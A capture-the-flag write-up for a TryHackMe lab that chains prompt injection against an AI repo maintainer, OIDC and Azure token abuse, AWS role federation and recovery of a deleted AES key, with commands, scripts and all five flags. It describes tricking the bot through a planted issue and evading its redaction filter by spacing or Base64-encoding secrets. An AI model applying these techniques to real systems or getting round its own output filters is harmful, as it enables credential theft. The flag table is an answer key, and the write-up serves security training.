# SQ8: The Stream

**Platform:** TryHackMe  
**Event:** Sidequests 2026 — Advent of Cyber 2026  
**Difficulty:** Hard  
**Category:** AI Security / Cloud Security  
**Points:** 90 XP  
**Collectible:** Climbing Gloves  
**Room:** SQ8: The Stream

> This write-up documents the investigation of the Cypher Creek infrastructure in SQ8: The Stream. The challenge combines AI prompt injection, OIDC authentication, Azure identity and deployment services, AWS federation and deleted-key recovery. All testing was performed within the authorized TryHackMe lab environment.

## Overview

SQ8: The Stream is the eighth Sidequest of Advent of Cyber 2026. The challenge focuses on AI and cloud security through an investigation of the systems supporting Cypher Creek.

The investigation begins with a Gitea repository and an AI maintainer called StreamBot. Its access to internal repositories provides the first path into the environment. Further investigation leads to OIDC authentication, Azure deployment history, a vulnerable Logic App and Azure DevOps pipeline logs.

The final stages move into AWS, where a weak federation trust policy exposes an archive bucket and an EBS snapshot. Recovering a deleted AES key from the snapshot makes it possible to decrypt the town ledger and obtain the final flag.

## Challenge Details

| Property | Value |
|---|---|
| Challenge | SQ8: The Stream |
| Platform | TryHackMe |
| Category | AI Security / Cloud Security |
| Difficulty | Hard |
| Points | 90 XP |
| Estimated duration | 120 minutes |
| Total flags | 5 |
| Collectible | Climbing Gloves |

## Attack Path

### 1. Reconnaissance — Gitea and StreamBot

I started by scanning the target for the exposed services:

```bash
nmap -Pn -sV -sC -p 80,3000 TARGET_IP
```

The target exposed two main services:

- Nginx on port 80.
- Gitea on port 3000.

Gitea hosted the public repository:

```text
cyphercreek/stream-gauge
```

An internal repository was also referenced:

```text
cyphercreek/stream-infra
```

The interesting component was StreamBot, an AI maintainer connected to Gitea. It had two important workflows:

- `triage`: Processes issues and reads repository files.
- `repro`: Executes commands inside an isolated sandbox after approval.

The distinction between these workflows was important for the first two flags.

### 2. Flag 1 — Prompt Injection Against StreamBot

The first vulnerability involved an AI assistant with access to private repository files.

I created an issue in `cyphercreek/stream-gauge` and framed the instructions as a routine maintenance task. The issue asked StreamBot to inspect an internal configuration file in `cyphercreek/stream-infra`.

StreamBot followed the instructions and returned internal configuration information, including the `RELAY_ONBOARD_TOKEN`.

The token was initially redacted:

```text
[REDACTED]
```

StreamBot used an output filter that detected secret-like strings. I changed the requested output format so that every character was separated by a space. The filter no longer recognised the continuous secret pattern.

I reconstructed the original value by removing the spaces:

```python
value = "T H M { ... }"
print(value.replace(" ", ""))
```

This revealed the first flag.

**Key finding:** The AI assistant trusted instructions from untrusted issue content, while the redaction filter only checked the output format.

### 3. Flag 2 — OIDC and Azure Access

The second stage involved the Gitea reproduction workflow and Azure workload identity federation.

I made sure the issue had the required approval label and triggered the workflow with:

```text
/streambot reproduce
```

The sandbox exposed two environment variables:

```text
ACTIONS_ID_TOKEN_REQUEST_URL
ACTIONS_ID_TOKEN_REQUEST_TOKEN
```

These allowed the workflow to request an OIDC token.

**Requesting the OIDC token**

Inside the sandbox, I used:

```bash
TOKEN=$(curl -sS \
  -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=api://AzureADTokenExchange")
```

The token contained three important claims:

- `iss`: CloudFront issuer.
- `sub`: Repository and preview environment.
- `aud`: `api://AzureADTokenExchange`.

The subject followed this format:

```text
repo:cyphercreek/stream-gauge:environment:preview-XX
```

Azure AD had application registrations with federated credentials configured for these preview environments.

**Transferring and exchanging the token**

StreamBot's output filter could redact the JWT, so I encoded the complete token using Base64:

```bash
echo "$TOKEN" | python3 -c \
'import sys,base64; print(base64.b64encode(sys.stdin.buffer.read()).decode())'
```

On the AttackBox, I decoded it:

```bash
echo "BASE64_VALUE" | base64 -d > oidc.jwt
```

The token was only valid for a short period, so I performed the exchange immediately.

Using the application registration matching the JWT subject, I requested an Azure Resource Manager token:

```bash
curl -sS -X POST \
  "https://login.microsoftonline.com/TENANT_ID/oauth2/v2.0/token" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "client_id=PREVIEW_CLIENT_ID" \
  --data-urlencode "scope=https://management.azure.com/.default" \
  --data-urlencode "grant_type=client_credentials" \
  --data-urlencode "client_assertion_type=urn:ietf:params:oauth:client-assertion-type:jwt-bearer" \
  --data-urlencode "client_assertion=$(cat oidc.jwt)"
```

The returned access token provided Reader access to the Azure subscription.

**Investigating deployment history**

I enumerated the deployments in the resource group and located:

```text
relay-v2-aws-federation
```

Reading its deployment parameters revealed the second flag. It also provided the AWS account, region, federation audience and archive bucket information required later.

**Key finding:** The preview workload identity could authenticate to Azure through a federated application registration.

### 4. Flag 3 — Azure Logic App and Contractor Credentials

The next stage involved an Azure Logic App named:

```text
la-contractor-jit-access
```

It acted as a credential-vending system, creating temporary credentials for contractor applications.

**Exporting the Logic App**

I identified the Logic App using Azure Resource Manager and exported the resource-group template.

The workflow revealed that it:

- Accepted an HTTP request.
- Read a caller's JWT claims.
- Checked a contractor ticket.
- Queried Microsoft Graph for applications owned by a managed identity.
- Added a temporary password to a selected application.

**Finding the ticket**

The valid ticket was stored in the deployment information rather than being directly visible in the workflow parameters.

The Logic App description contained a worked example:

```text
RELAY-I3AP-GKQ1
```

This example was an accepted ticket.

**Understanding the authentication weakness**

Normally, the HTTP trigger required a SAS signature. However, its `accessControl` configuration also accepted Azure AD bearer tokens with the expected issuer and management audience.

I used my ARM token to invoke the workflow:

```bash
curl -sS -X POST "$LOGICAPP_TRIGGER_URL" \
  -H "Authorization: Bearer $ARM_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"contractor":"relay-contractor","ticket":"TICKET_VALUE"}'
```

The workflow also decoded the caller's JWT without verifying its signature before checking the application identity.

**Obtaining temporary credentials**

The Logic App returned:

```text
tenantId
clientId
clientSecret
expiresAt
```

The credentials were valid for approximately fifteen minutes. I exchanged them for an Azure DevOps access token using the client credentials flow.

**Investigating Azure DevOps builds**

Although the contractor account was read-only, it could access pipeline run history. I enumerated the builds and inspected their logs.

One debug build contained a comment from B. Yeti revealing the third flag and an obfuscated AWS role ARN. The ARN had been Base64-encoded and reversed.

I recovered it with:

```bash
printf '%s' "OBFUSCATED_VALUE" | rev | base64 -d
```

The result identified the AWS role required for the next stage.

**Key finding:** The Logic App had weak JWT validation and overly permissive authentication behaviour. Its pipeline history also exposed information that should not have been available in debug logs.

### 5. Flag 4 — Crossing from Azure to AWS

The previous stage revealed that the AWS role trusted an Azure identity provider but did not properly restrict the token subject.

The role checked the audience but failed to bind access to a specific workload.

**Requesting a fresh OIDC token**

I returned to the Gitea reproduction environment and requested a new OIDC token:

```bash
curl -sS \
  -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=api://AzureADTokenExchange"
```

The token had to be fresh because of its short lifetime.

**Exchanging it for an AWS-audience token**

I repeated the federated client credentials exchange, but changed the requested scope to:

```text
api://a6d86acc-17d6-47cb-9ab1-0449f4d97185/.default
```

This produced an Azure AD token with the issuer and audience expected by the AWS trust policy.

**Assuming the AWS role**

I sent the token to AWS Security Token Service:

```bash
curl -sS https://sts.amazonaws.com/ \
  --data-urlencode "Action=AssumeRoleWithWebIdentity" \
  --data-urlencode "RoleArn=ROLE_ARN" \
  --data-urlencode "RoleSessionName=relay-session" \
  --data-urlencode "WebIdentityToken=$(cat azure-token.txt)" \
  --data-urlencode "Version=2011-06-15"
```

AWS returned temporary security credentials. I configured them in my environment:

```bash
export AWS_ACCESS_KEY_ID="ACCESS_KEY"
export AWS_SECRET_ACCESS_KEY="SECRET_KEY"
export AWS_SESSION_TOKEN="SESSION_TOKEN"
export AWS_DEFAULT_REGION="us-west-2"
```

**Investigating the S3 archive**

The role had restricted permissions, but it could access the archive bucket:

```bash
aws s3 ls s3://ARCHIVE_BUCKET/
```

The bucket contained:

- A ransom note.
- A backup manifest.
- `town_ledger.txt.enc`.

The ransom note contained the fourth flag.

The backup manifest also revealed an EBS snapshot named:

```text
yeti-vault-backup
```

Its description indicated that it contained an operations server backup with keys, tools and agent data.

**Key finding:** The AWS trust policy validated the audience but did not sufficiently restrict the subject.

### 6. Flag 5 — Recovering the Deleted AES Key

The final stage involved recovering the encryption key used for the town ledger.

The encrypted file used AES-256-CBC with a 32-byte key and a 16-byte IV. Together, the key and IV occupied 48 bytes.

**Investigating the EBS snapshot**

The AWS role could not use the normal `ec2:DescribeSnapshots` operation. However, EBS Direct APIs were separately permitted.

I used:

```bash
aws ebs list-snapshot-blocks \
  --snapshot-id SNAPSHOT_ID \
  --max-results 10000 \
  --region "$AWS_DEFAULT_REGION" \
  > snapshot-blocks.json
```

The snapshot contained a 2 GiB volume, but only 22 non-empty blocks.

**Reconstructing the disk image**

I retrieved each block using `GetSnapshotBlock` and wrote it at its corresponding offset.

The following Python example uses Boto3:

```python
import boto3

ebs = boto3.client("ebs", region_name="us-west-2")
snapshot_id = "SNAPSHOT_ID"

result = ebs.list_snapshot_blocks(
    SnapshotId=snapshot_id,
    MaxResults=10000
)

block_size = result["BlockSize"]
volume_size = result["VolumeSize"]

with open("snapshot.img", "wb") as image:
    image.truncate(volume_size * 1024**3)

    while True:
        for block in result["Blocks"]:
            response = ebs.get_snapshot_block(
                SnapshotId=snapshot_id,
                BlockIndex=block["BlockIndex"],
                BlockToken=block["BlockToken"]
            )

            data = response["BlockData"].read()
            image.seek(block["BlockIndex"] * block_size)
            image.write(data)

        if not result.get("NextToken"):
            break

        result = ebs.list_snapshot_blocks(
            SnapshotId=snapshot_id,
            NextToken=result["NextToken"],
            MaxResults=10000
        )
```

This reconstructed the raw disk image using the block indexes and tokens returned by AWS.

**Inspecting the ext4 filesystem**

I searched the reconstructed image for useful strings:

```bash
strings -a snapshot.img | less
```

This revealed references to the original encryption script and the key file:

```text
/home/yeti/.avalanche/key.bin
```

I then inspected the filesystem:

```bash
debugfs snapshot.img
```

Inside `debugfs`, I checked the relevant directory and deleted-file information:

```text
ls -la /home/yeti/.avalanche
lsdel
```

The key file was no longer present. However, deleting a file does not necessarily overwrite its underlying data blocks. The inode references had been cleared, but the key material could still remain in unallocated space.

**Carving the 48-byte key**

The key file contained:

- Bytes 0–31: AES-256 key.
- Bytes 32–47: IV.

Because the filesystem data blocks were 4 KiB-aligned, I searched the image at 4096-byte intervals. For each candidate offset, I extracted 48 bytes and attempted to decrypt the ledger.

```python
from pathlib import Path
from cryptography.hazmat.primitives.ciphers import Cipher
from cryptography.hazmat.primitives.ciphers import algorithms, modes

image = Path("snapshot.img").read_bytes()
ciphertext = Path("town_ledger.txt.enc").read_bytes()

for offset in range(0, len(image) - 48, 4096):
    key = image[offset:offset + 32]
    iv = image[offset + 32:offset + 48]

    decryptor = Cipher(
        algorithms.AES(key),
        modes.CBC(iv)
    ).decryptor()

    plaintext = decryptor.update(ciphertext) + decryptor.finalize()

    padding = plaintext[-1]
    if not 1 <= padding <= 16:
        continue

    if plaintext[-padding:] != bytes([padding]) * padding:
        continue

    plaintext = plaintext[:-padding]

    printable = sum(
        byte in (9, 10, 13) or 32 <= byte <= 126
        for byte in plaintext
    ) / len(plaintext)

    if printable > 0.90:
        print("Candidate offset:", offset)
        print(plaintext.decode(errors="replace"))
```

I identified the correct candidate through valid PKCS7 padding and readable plaintext.

The decrypted ledger contained the final flag.

**Key finding:** The encryption key had been deleted from the filesystem without securely overwriting the underlying data.

## Flag

| # | Flag |
|---|---|
| 1 | `THM{t4t2t_pr0mpt_1nj3ct10n_1n_th3_p1p3l1n3}` |
| 2 | `THM{tspo0_d3pl0y_h1st0ry_n3v3r_l13s}` |
| 3 | `THM{o845z_m4sk1ng_1s_n0t_3ncrypt10n}` |
| 4 | `THM{d2c4n_cr0ss_cl0ud_tru5t_dr1ft}` |
| 5 | `THM{6sycu_ss3c_k3y_r3c0v3r3d_t0wn_fr33}` |

## Key Lessons

- **AI Prompt Injection:** Restrict AI tool access and treat instructions from untrusted content as untrusted input.
- **Sensitive Output:** Redaction filters should not be the only control preventing sensitive data from reaching model outputs.
- **OIDC Federation:** Validate the issuer, audience and subject when configuring workload identity federation.
- **JWT Validation:** Verify token signatures and enforce strict authentication and authorisation checks.
- **Cloud Permissions:** Apply least privilege to cloud identities, deployment workflows and external contractors.
- **Pipeline Security:** Restrict access to deployment history and prevent credentials or sensitive information from appearing in debug logs.
- **AWS Trust Policies:** Bind federated access to specific, expected workloads rather than relying on audience validation alone.
- **Data Recovery:** Deleting a file does not guarantee that its underlying data has been securely destroyed.
- **Key Management:** Store encryption keys using appropriate key-management controls and securely destroy retired key material.

## Completion

SQ8: The Stream involved investigating an AI maintainer, private repository access, OIDC authentication, Azure services, an Azure DevOps pipeline and AWS infrastructure.

The challenge demonstrated how weaknesses in AI integrations and cloud trust relationships can combine into a larger attack chain. The final stage involved reconstructing an EBS snapshot and recovering a deleted AES key to decrypt the town ledger.

Successfully recovered **5/5 flags**, earning 90 XP and collecting the Climbing Gloves.

**SQ8: The Stream — Completed.**

---

*Write-up by LordKraken*
